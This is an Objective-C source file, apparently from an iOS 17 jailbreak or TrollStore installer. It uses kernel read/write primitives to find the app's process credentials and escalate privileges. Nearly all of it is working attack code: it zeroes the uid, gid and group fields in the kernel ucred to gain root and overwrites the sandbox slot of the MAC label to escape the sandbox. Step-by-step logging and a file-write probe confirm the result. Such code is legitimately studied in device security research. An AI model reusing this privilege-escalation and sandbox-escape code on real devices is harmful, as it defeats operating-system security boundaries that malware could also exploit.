#import "PEBypass.h"
#import "TIDLogger.h"
#import "TIDRecovery.h"

#import <UIKit/UIDevice.h>
#include <sys/param.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>

// libproc.h is absent from the bundled iPhoneOS16.5 SDK, but these
// libSystem functions are present at runtime.
#ifndef PROC_ALL_PIDS
#define PROC_ALL_PIDS 1
#endif
int proc_listpids(uint32_t type, uint32_t typeinfo, void *buffer, int buffersize) __attribute__((weak_import));
int proc_pidpath(int pid, void *buffer, uint32_t buffersize) __attribute__((weak_import));
int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize) __attribute__((weak_import));

#include "Lara/utils.h"
#include "Lara/darksword.h"
#include "Lara/offsets.h"

extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t VM_MAX_KERNEL_ADDRESS;
uint64_t sbx_ucredbyproc(uint64_t proc);

// Dopamine ucred layout (BaseBin/libjailbreak/src/info.c).
#define TID_UCRED_UID    0x18
#define TID_UCRED_RUID   0x1C
#define TID_UCRED_SVUID  0x20
#define TID_UCRED_GROUPS 0x28
#define TID_UCRED_RGID   0x68
#define TID_UCRED_SVGID  0x6C
#define TID_UCRED_LABEL  0x78

// Dopamine proc_ro layout for iOS 15.2+.
#define TID_PROC_RO_CSFLAGS 0x1C

#define TID_LABEL_SANDBOX_SLOT 0x10
#define TID_CS_PLATFORM_BINARY 0x04000000
#define TID_CS_OPS_STATUS      0x0

static NSString *const kTIDPEVersion = @"SAFE-PE-v6";

static NSString *TIDHexBytes(const uint8_t *bytes, size_t length)
{
	NSMutableString *result = [NSMutableString stringWithCapacity:length * 2];
	for (size_t i = 0; i < length; i++) {
		[result appendFormat:@"%02x", bytes[i]];
	}
	return result.copy;
}

static void TIDPELog(NSString *format, ...)
{
	va_list arguments;
	va_start(arguments, format);
	NSString *message = [[NSString alloc] initWithFormat:format arguments:arguments];
	va_end(arguments);
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[pe] %@", message]];
}

static void TIDFlushNow(void);

// Stage markers are also visible in the on-screen log. If the device reboots,
// the last marker the user saw tells us exactly which write caused it.
static double sLastStageSeconds = 0.0;

static void TIDStage(NSString *stage)
{
	double now = TIDLogElapsedSeconds();
	double delta = sLastStageSeconds > 0.0 ? now - sLastStageSeconds : 0.0;
	sLastStageSeconds = now;
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[stage] %@ (T+%.3fs, +%.3fs from previous stage)",
	                              stage, now, delta]];
	// Persist the marker and upload it BEFORE the following kernel write. A
	// panic inside ds_kwrite* then leaves both the file and the bridge with
	// the exact stage that was about to touch the kernel.
	[[TIDRecovery shared] setStage:stage detail:nil];
	TIDFlushNow();
}

static void TIDFlushNow(void)
{
	[[TIDLogger sharedLogger] flushSync];
}

// Every failure goes through one place: the on-screen line states the exact
// stage and the exact reason, the recovery record stores the same text, and
// the technical log keeps the address/value that caused it.
static BOOL TIDPEFail(NSString *stage, NSString *reason)
{
	TIDPELog(@"ERROR at %@: %@", stage.length ? stage : @"kernel-write", reason);
	if (stage.length) [[TIDRecovery shared] setStage:stage detail:reason];
	else [[TIDRecovery shared] setDetail:reason];
	[[TIDRecovery shared] setError:reason];
	[[TIDLogger sharedLogger] userError:[NSString stringWithFormat:@"PE failed at %@: %@", stage, reason]];
	TIDFlushNow();
	return NO;
}

static bool TIDIsKernelPointer(uint64_t address)
{
	return address > VM_MIN_KERNEL_ADDRESS && address < VM_MAX_KERNEL_ADDRESS;
}

// Every write is verified against its own readback. If a single field does not
// stick, we abort before touching anything else or installing TrollStore.
static BOOL TIDWrite32Checked(uint64_t address, uint32_t value, const char *name)
{
	uint32_t before = ds_kread32(address);
	TIDPELog(@"write 32 %s at 0x%llx before=0x%x target=0x%x", name,
	         (unsigned long long)address, before, value);
	ds_kwrite32(address, value);
	uint32_t actual = ds_kread32(address);
	if (actual != value) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"write %s failed at 0x%llx: wanted 0x%x readback 0x%x",
		                      name, (unsigned long long)address, value, actual]);
	}
	TIDPELog(@"write 32 %s verified at 0x%llx: 0x%x -> 0x%x", name,
	         (unsigned long long)address, before, actual);
	return YES;
}

static BOOL TIDWrite64Checked(uint64_t address, uint64_t value, const char *name)
{
	uint64_t before = ds_kread64(address);
	TIDPELog(@"write 64 %s at 0x%llx before=0x%llx target=0x%llx", name,
	         (unsigned long long)address, (unsigned long long)before, (unsigned long long)value);
	ds_kwrite64(address, value);
	uint64_t actual = ds_kread64(address);
	if (actual != value) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"write %s failed at 0x%llx: wanted 0x%llx readback 0x%llx",
		                      name, (unsigned long long)address,
		                      (unsigned long long)value, (unsigned long long)actual]);
	}
	TIDPELog(@"write 64 %s verified at 0x%llx: 0x%llx -> 0x%llx", name,
	         (unsigned long long)address, (unsigned long long)before, (unsigned long long)actual);
	return YES;
}

// Lara's kwrite32 is a 32-byte read/modify/write. Doing six separate ones over
// overlapping ucred fields means seven kernel writes with overlapping windows.
// Instead, build one 32-byte image per region, zero only the fields we need and
// write it once. Every other byte (including the label pointer) is preserved.
static BOOL TIDWriteUcredBlock(uint64_t ucred, uint32_t base, const uint32_t *relativeOffsets,
                               size_t count, const char *name)
{
	uint8_t image[32];
	uint8_t before[32];
	ds_kread(ucred + base, image, sizeof(image));
	memcpy(before, image, sizeof(image));

	NSMutableString *fields = [NSMutableString string];
	for (size_t i = 0; i < count; i++) {
		if (i > 0) [fields appendString:@","];
		[fields appendFormat:@"0x%lx", (unsigned long)relativeOffsets[i]];
	}
	TIDPELog(@"block %s at 0x%llx base=0x%x fields=[%@] before=%@", name,
	         (unsigned long long)(ucred + base), base, fields, TIDHexBytes(before, sizeof(before)));

	for (size_t i = 0; i < count; i++) {
		*(uint32_t *)(image + relativeOffsets[i]) = 0;
	}
	ds_kwrite(ucred + base, image, sizeof(image));
	for (size_t i = 0; i < count; i++) {
		uint32_t actual = ds_kread32(ucred + base + relativeOffsets[i]);
		if (actual != 0) {
			return TIDPEFail(@"", [NSString stringWithFormat:@"%s write failed at ucred+0x%x: wanted 0 readback 0x%x",
			                      name, base + relativeOffsets[i], actual]);
		}
	}
	TIDPELog(@"block %s verified at 0x%llx after=%@", name,
	         (unsigned long long)(ucred + base), TIDHexBytes(image, sizeof(image)));
	return YES;
}

uint64_t TIDFindLaunchdProc(void)
{
	uint64_t proc = procbyname("launchd");
	if (TIDIsKernelPointer(proc)) {
		TIDPELog(@"launchd resolved by name: 0x%llx", (unsigned long long)proc);
		return proc;
	}

	// Dopamine proc_find() retries the list walk to survive concurrent changes.
	for (int attempt = 0; attempt < 5; attempt++) {
		proc = procbypid(1);
		if (TIDIsKernelPointer(proc)) {
			TIDPELog(@"launchd resolved via pid 1 fallback (attempt %d): 0x%llx", attempt + 1, (unsigned long long)proc);
			return proc;
		}
	}

	int count = 0;
	proc_entry_t *list = proclist("launchd", &count);
	if (list) {
		for (int i = 0; i < count; i++) {
			if (TIDIsKernelPointer(list[i].kaddr)) {
				proc = list[i].kaddr;
				break;
			}
		}
		free_proclist(list);
		if (TIDIsKernelPointer(proc)) {
			TIDPELog(@"launchd resolved via proclist fallback: 0x%llx", (unsigned long long)proc);
			return proc;
		}
	}

	// Dopamine's userland pattern: enumerate PIDs and match /sbin/launchd.
	int pidCount = proc_listpids(PROC_ALL_PIDS, 0, NULL, 0);
	if (pidCount > 0) {
		pid_t *pids = calloc((size_t)pidCount, sizeof(pid_t));
		if (pids) {
			int found = proc_listpids(PROC_ALL_PIDS, 0, pids, (int)(pidCount * sizeof(pid_t)));
			for (int i = 0; i < found; i++) {
				char path[4 * MAXPATHLEN];
				int length = proc_pidpath(pids[i], path, sizeof(path));
				if (length <= 0) continue;
				if (strcmp(path, "/sbin/launchd") != 0) continue;
				uint64_t candidate = procbypid(pids[i]);
				if (TIDIsKernelPointer(candidate)) {
					proc = candidate;
					break;
				}
			}
			free(pids);
		}
	}
	if (TIDIsKernelPointer(proc)) {
		TIDPELog(@"launchd resolved via /sbin/launchd path fallback: 0x%llx", (unsigned long long)proc);
		return proc;
	}

	// Diagnostic only. We never steal launchd's ucred: that bypasses ucred
	// refcounting and is what caused reboots.
	TIDPELog(@"launchd lookup unavailable; continuing with direct ucred patch");
	return 0;
}

BOOL TIDAcquireRootAndUnsandbox(void)
{
	// Never patch on an unsupported firmware: wrong offsets can panic the kernel.
	TIDStage(@"pe-check-version");
	BOOL supportedVersion = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.0") &&
	                        !SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.3.2");
	if (!supportedVersion) {
		return TIDPEFail(@"pe-check-version", [NSString stringWithFormat:@"iOS %@ is outside 17.0 - 17.3.1",
		                                      [UIDevice currentDevice].systemVersion]);
	}

	// Require Lara's patchfound offsets. Never guess them for a kernel write.
	TIDStage(@"pe-check-offsets");
	if (!off_proc_p_proc_ro || !off_proc_ro_p_ucred || !off_ucred_cr_label ||
	    !off_proc_p_flag || !off_proc_p_pid) {
		return TIDPEFail(@"pe-check-offsets", [NSString stringWithFormat:
		    @"Lara offsets incomplete (proc_ro=0x%x ucred=0x%x label=0x%x flag=0x%x pid=0x%x)",
		    off_proc_p_proc_ro, off_proc_ro_p_ucred, off_ucred_cr_label,
		    off_proc_p_flag, off_proc_p_pid]);
	}

	TIDPELog(@"%@: two ucred block writes + one label write, no proc_ro/platformization writes", kTIDPEVersion);
	TIDPELog(@"kernel context: base=0x%llx slide=0x%llx valid_range=[0x%llx,0x%llx]",
	         (unsigned long long)ds_get_kernel_base(), (unsigned long long)ds_get_kernel_slide(),
	         (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS);
	TIDPELog(@"caller context: pid=%d uid=%d gid=%d", getpid(), getuid(), getgid());
	uint32_t codeSigningStatus = 0;
	if (csops && csops(getpid(), TID_CS_OPS_STATUS, &codeSigningStatus, sizeof(codeSigningStatus)) == 0) {
		TIDPELog(@"csops status=0x%x", codeSigningStatus);
	} else {
		TIDPELog(@"csops unavailable (errno=%d)", errno);
	}

	// Send everything collected so far BEFORE the first kernel write. If the
	// device reboots during the patch, the bridge still has the diagnostics.
	TIDFlushNow();

	// The old code walked the whole process list here to find launchd. That
	// walk is diagnostic only and reads many kernel objects before the patch;
	// with a marginal PAC gadget it can panic right after "pe-start". It is
	// removed from the active path. No launchd ucred is ever stolen.
	TIDPELog(@"launchd walk skipped: not needed for direct ucred patch");

	TIDStage(@"pe-resolve-proc");
	uint64_t proc = ds_get_our_proc();
	if (!TIDIsKernelPointer(proc)) proc = ourproc();
	if (!TIDIsKernelPointer(proc)) proc = procbypid(getpid());
	if (!TIDIsKernelPointer(proc)) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"cannot resolve our proc: pid=%d base=0x%llx", getpid(),
		    (unsigned long long)ds_get_kernel_base()]);
	}
	uint32_t kernelPid = ds_kread32(proc + off_proc_p_pid);
	if (kernelPid != (uint32_t)getpid()) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"proc pid mismatch: kernel=%u user=%d proc=0x%llx",
		    kernelPid, getpid(), (unsigned long long)proc]);
	}

	// Dopamine proc_ucred() uses plain PAC-stripped pointers. SMR-decoding them
	// can point at the wrong object on iOS 17.
	TIDStage(@"pe-read-proc-ro");
	uint64_t procRO = ds_kreadptr(proc + off_proc_p_proc_ro);
	if (!TIDIsKernelPointer(procRO)) {
		uint64_t smrProcRO = ds_kreadsmrptr(proc + off_proc_p_proc_ro);
		TIDPELog(@"proc_ro plain pointer invalid; SMR candidate=0x%llx", (unsigned long long)smrProcRO);
		if (TIDIsKernelPointer(smrProcRO)) procRO = smrProcRO;
	}
	if (!TIDIsKernelPointer(procRO)) {
		return TIDPEFail(@"pe-read-proc-ro", [NSString stringWithFormat:
		    @"invalid proc_ro pointer 0x%llx at proc+0x%x (valid 0x%llx-0x%llx)",
		    (unsigned long long)procRO, off_proc_p_proc_ro,
		    (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS]);
	}

	TIDStage(@"pe-read-ucred");
	uint64_t ucred = ds_kreadptr(procRO + off_proc_ro_p_ucred);
	uint64_t laraUcred = sbx_ucredbyproc(proc);
	TIDPELog(@"ucred candidates: dopamine=0x%llx lara=0x%llx",
	         (unsigned long long)ucred, (unsigned long long)laraUcred);
	if (!TIDIsKernelPointer(ucred)) ucred = laraUcred;
	if (!TIDIsKernelPointer(ucred)) ucred = ds_kreadsmrptr(procRO + off_proc_ro_p_ucred);
	if (!TIDIsKernelPointer(ucred)) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"invalid ucred pointer 0x%llx at proc_ro+0x%x",
		    (unsigned long long)ucred, off_proc_ro_p_ucred]);
	}

	// Strongest possible guard that we found OUR ucred: its uid must match
	// what the kernel reports to userland before we modify it.
	int32_t beforeUid = (int32_t)ds_kread32(ucred + TID_UCRED_UID);
	int32_t beforeGid = (int32_t)ds_kread32(ucred + TID_UCRED_RGID);
	int32_t userUid = (int32_t)getuid();
	if (beforeUid <= 0 || beforeUid > 65535 || beforeUid != userUid) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"ucred uid %d does not match getuid() %d (ucred=0x%llx)",
		    (int)beforeUid, (int)userUid, (unsigned long long)ucred]);
	}

	TIDStage(@"pe-read-label");
	uint64_t label = ds_kreadptr(ucred + TID_UCRED_LABEL);
	if (!TIDIsKernelPointer(label)) label = ds_kreadsmrptr(ucred + TID_UCRED_LABEL);
	if (!TIDIsKernelPointer(label)) {
		return TIDPEFail(@"pe-read-label", [NSString stringWithFormat:
		    @"invalid MAC label pointer 0x%llx at ucred+0x%x",
		    (unsigned long long)label, TID_UCRED_LABEL]);
	}

	TIDStage(@"pe-read-sandbox-slot");
	uint64_t sandboxBefore = ds_kread64(label + TID_LABEL_SANDBOX_SLOT);
	BOOL plausibleSandbox = TIDIsKernelPointer(sandboxBefore) ||
	                        sandboxBefore == 0 || sandboxBefore == (uint64_t)-1;
	if (!plausibleSandbox) {
		return TIDPEFail(@"pe-read-sandbox-slot", [NSString stringWithFormat:
		    @"implausible sandbox slot 0x%llx at label+0x%x",
		    (unsigned long long)sandboxBefore, TID_LABEL_SANDBOX_SLOT]);
	}

	TIDPELog(@"validated: proc=0x%llx proc_ro=0x%llx ucred=0x%llx label=0x%llx uid=%d gid=%d sandboxBefore=0x%llx",
	         (unsigned long long)proc, (unsigned long long)procRO,
	         (unsigned long long)ucred, (unsigned long long)label,
	         (int)beforeUid, (int)beforeGid, (unsigned long long)sandboxBefore);
	TIDPELog(@"offsets: proc_ro=0x%x pid=0x%x flag=0x%x ucred=0x%x label=0x%x",
	         off_proc_p_proc_ro, off_proc_p_pid, off_proc_p_flag,
	         off_proc_ro_p_ucred, off_ucred_cr_label);

	// Last flush immediately before the first kernel write.
	TIDFlushNow();
	TIDStage(@"pe-validated-before-writes");
	TIDPELog(@"kernel-write observer armed; exact write addresses will be recorded");
	TIDInstallKernelWriteObserver();

	// SAFE-PE-v5: two 32-byte ucred writes instead of six overlapping ones.
	// Block 1 (ucred+0x18): uid, ruid, svuid, groups.
	static const uint32_t kPosixFields[] = {
		TID_UCRED_UID - 0x18,
		TID_UCRED_RUID - 0x18,
		TID_UCRED_SVUID - 0x18,
		TID_UCRED_GROUPS - 0x18
	};
	TIDStage(@"writing-ucred-block1");
	if (!TIDWriteUcredBlock(ucred, 0x18, kPosixFields,
	                        sizeof(kPosixFields) / sizeof(kPosixFields[0]), "ucred.posix")) goto fail;
	TIDStage(@"ucred-block1-ok");
	TIDPELog(@"post-block1 state: uid=%d gid=%d", getuid(), getgid());

	// Block 2 (ucred+0x68): rgid and svgid. The label pointer at +0x78 is
	// preserved byte-for-byte by the read/modify/write image.
	static const uint32_t kGidFields[] = {
		TID_UCRED_RGID - 0x68,
		TID_UCRED_SVGID - 0x68
	};
	TIDStage(@"writing-ucred-block2");
	if (!TIDWriteUcredBlock(ucred, 0x68, kGidFields,
	                        sizeof(kGidFields) / sizeof(kGidFields[0]), "ucred.gids")) goto fail;
	TIDStage(@"pe-ucred-root-ok");
	TIDPELog(@"post-block2 state: uid=%d gid=%d", getuid(), getgid());

	// This is the unsandbox step. Lara's sbx_escape() chain patching is not
	// performed: it rewrites sandbox extension objects and can panic iOS 17,
	// while this single label write removes the sandbox policy outright.
	TIDStage(@"writing-label-sandbox");
	if (!TIDWrite64Checked(label + TID_LABEL_SANDBOX_SLOT, (uint64_t)-1, "label.sandbox")) goto fail;
	TIDStage(@"pe-label-cleared");
	TIDPELog(@"sandbox slot after=0x%llx uid=%d gid=%d",
	         (unsigned long long)ds_kread64(label + TID_LABEL_SANDBOX_SLOT), getuid(), getgid());

	// P_SUGID and the proc flag write are intentionally omitted. Dopamine's
	// own implementation has `flag &= P_SUGID` (keeps the bit) and the flag is
	// not needed for uid 0 or for TrollStore installation.

	if (getuid() != 0 || getgid() != 0) {
		TIDPEFail(@"pe-ucred-root-ok", [NSString stringWithFormat:
		    @"root verification failed: uid=%d gid=%d", getuid(), getgid()]);
		goto fail;
	}

	// SAFE-PE-v5: no proc_ro.csflags / CS_PLATFORM_BINARY write. That is the
	// only write into a protected read-only kernel structure and it happens
	// after root, which matches the observed "reboot right after the patch".
	// TrollStore Helper needs root and unsandbox, not platformization.
	TIDStage(@"pe-platformization-skipped");

	// Userland proof that the sandbox is really gone.
	const char *probePath = "/var/mobile/.tid_unsandbox_probe";
	int fd = open(probePath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	int probeErrno = errno;
	if (fd >= 0) {
		close(fd);
		unlink(probePath);
	}
	TIDPELog(@"sandbox probe path=%s fd=%d errno=%d (%s): %@",
	         probePath, fd, probeErrno, strerror(probeErrno), fd >= 0 ? @"writable" : @"not writable");
	if (fd < 0) {
		TIDPEFail(@"pe-label-cleared", [NSString stringWithFormat:
		    @"sandbox still active: open(%s) errno=%d (%s)",
		    probePath, probeErrno, strerror(probeErrno)]);
		goto fail;
	}

	TIDStage(@"pe-done-unsandboxed");
	[[TIDLogger sharedLogger] userSuccess:@"Root acquired, sandbox removed"];
	TIDPELog(@"root acquired safely by direct ucred patch (uid=0 gid=0)");
	TIDPELog(@"final PE state: uid=%d gid=%d sandbox=cleared platformization=skipped csflags=untouched", getuid(), getgid());
	TIDRemoveKernelWriteObserver();
	TIDFlushNow();
	return YES;

fail:
	TIDRemoveKernelWriteObserver();
	TIDPELog(@"patch aborted safely; no TrollStore install attempted");
	TIDFlushNow();
	return NO;
}
